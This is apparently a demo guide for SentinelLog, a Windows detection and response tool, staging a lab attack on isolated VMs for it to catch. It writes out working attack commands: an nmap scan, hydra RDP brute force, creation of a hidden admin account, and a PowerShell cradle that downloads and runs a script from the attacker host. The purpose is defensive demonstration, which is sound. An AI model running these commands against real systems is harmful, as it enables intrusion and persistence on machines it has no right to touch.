# SentinelLog live demo guide

This walks through the holiday-weekend attack end to end: an attacker on Kali
brute-forces RDP on a Windows VM, breaks in, escalates to admin, and SentinelLog
detects it, builds one incident, alerts your phone, and blocks the attacker.

## 1. Lab setup and safety

- **Two VMs on an isolated host-only / internal network** (no bridge to your
  real LAN or the internet for the attack traffic).
  - **Windows VM** (victim + SentinelLog), e.g. `192.168.56.20`.
  - **Kali VM** (attacker), e.g. `192.168.56.66`.
- Only attack machines you own, on this isolated network.
- If you want Telegram alerts, give the Windows VM a second NAT adapter for
  internet, or run the server on your host while the agent runs on the VM.

> Edit `ATTACKER_IP` / host values to match your lab, or just use the offline
> demo (`scripts/run_demo.ps1`) which needs no Kali box.

## 2. Snapshot first

Take a VM snapshot of the Windows box **before** the demo. The attack creates a
user, changes group membership and (if response is live) disables accounts and
adds firewall rules. A snapshot lets you reset in seconds between runs.

## 3. Prepare the Windows VM (once)

Run an elevated PowerShell in the project folder:

```powershell
powershell -ExecutionPolicy Bypass -File scripts\install_windows.ps1
```

This enables the required auditing, turns on command-line + PowerShell logging,
installs Sysmon, and sets up the Python environment.

Then configure secrets and the demo account:

```powershell
Copy-Item config\secrets.example.yaml config\secrets.yaml
# edit config\secrets.yaml: set agent_api_key and (optional) telegram bot_token + chat_id
```

Create a deliberately weak target account so the brute force lands during the
demo (lab only):

```powershell
net user sysadmin P@ssw0rd1 /add
net localgroup "Remote Desktop Users" sysadmin /add
```

Enable RDP on the Windows VM (System Properties -> Remote). Add `sysadmin` to the
`response.safe_list_users` in `config/config.yaml` only if you do NOT want it
auto-disabled; for the full effect, leave it off the safe-list.

## 4. Start SentinelLog (Windows VM)

Three terminals (the agent one must be **Administrator**):

```powershell
.\scripts\run_server.ps1        # API + pipeline on :8000
.\scripts\run_dashboard.ps1     # dashboard on :8501
.\.venv\Scripts\python.exe -m agent --source windows   # elevated
```

Open the dashboard at `http://localhost:8501`. The Windows VM should appear
online on the **Hosts** page.

To arm real containment (block IP, disable account), set `response.enabled: true`
in `config/config.yaml`. Leave it `false` to demo in simulated mode first.

## 5. Run the attack (Kali VM)

Set a wordlist that contains the weak password so the guess succeeds.

**Stage 1 - Recon (port scan):**
```bash
nmap -Pn -p- 192.168.56.20
```

**Stage 2 - Brute force RDP:**
```bash
# small list ending in the real password so it 'cracks' live
printf 'admin\\nletmein\\nPassword1\\nP@ssw0rd1\\n' > rockyou-mini.txt
hydra -t 1 -V -l sysadmin -P rockyou-mini.txt rdp://192.168.56.20
# (ncrack -vv --user sysadmin -P rockyou-mini.txt rdp://192.168.56.20 also works)
```

**Stage 3 - Log in over RDP** with the cracked password (e.g. `xfreerdp`):
```bash
xfreerdp /u:sysadmin /p:'P@ssw0rd1' /v:192.168.56.20 +auth-only
```

**Stage 4 - Escalate / persist** (run inside the RDP session on the victim, or
via the authenticated session):
```cmd
net user svc_update P@ssw0rd123 /add
net localgroup Administrators svc_update /add
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://192.168.56.66/x.ps1')"
```

## 6. What you should see

| Stage | Windows events | SentinelLog reaction |
|------|----------------|----------------------|
| Recon | Sysmon ID 3 to many ports | `recon` stage; incident opens, score ~10 |
| Brute force | many 4625 from Kali IP | `brute_force` stage; **MEDIUM alert** |
| Login | 4624 (LogonType 10) + 4672 | `valid_access` stage; score rises |
| New user | 4720 | `persistence` stage |
| Admin add | 4732 (+ 4688 net.exe) | `privilege_escalation`; **CRITICAL alert** |
| PS cradle | 4104 | `execution` stage |

All of it lands in **one incident** on the Incidents page, with an ordered
timeline, the threat score climbing to 100, and the MITRE techniques listed.
If Telegram is configured, your phone gets the escalating alerts with a
**Block attacker** button.

## 7. Contain it

Tap **Block attacker** in Telegram, or click **Block attacker** on the incident
page. SentinelLog will (when `response.enabled: true`):

- add a Windows Firewall rule blocking the Kali IP,
- disable the `sysadmin` and `svc_update` accounts,
- log off their sessions.

The attacker's RDP session drops. The incident flips to **blocked** and every
action is recorded on the incident's **Response actions** table.

## 8. Reset

Restore the VM snapshot (or manually: `net user svc_update /delete`, re-enable
accounts, remove the firewall rule `netsh advfirewall firewall delete rule
name="SentinelLog Block 192.168.56.66"`, delete `data\sentinel.db`).

## Offline fallback (no Kali)

If the VM misbehaves on the day:

```powershell
.\scripts\run_server.ps1
.\scripts\run_dashboard.ps1
.\scripts\run_demo.ps1 -Reset        # replays the attack in real time
```

The dashboard fills in live and alerts fire, identical to the real run.
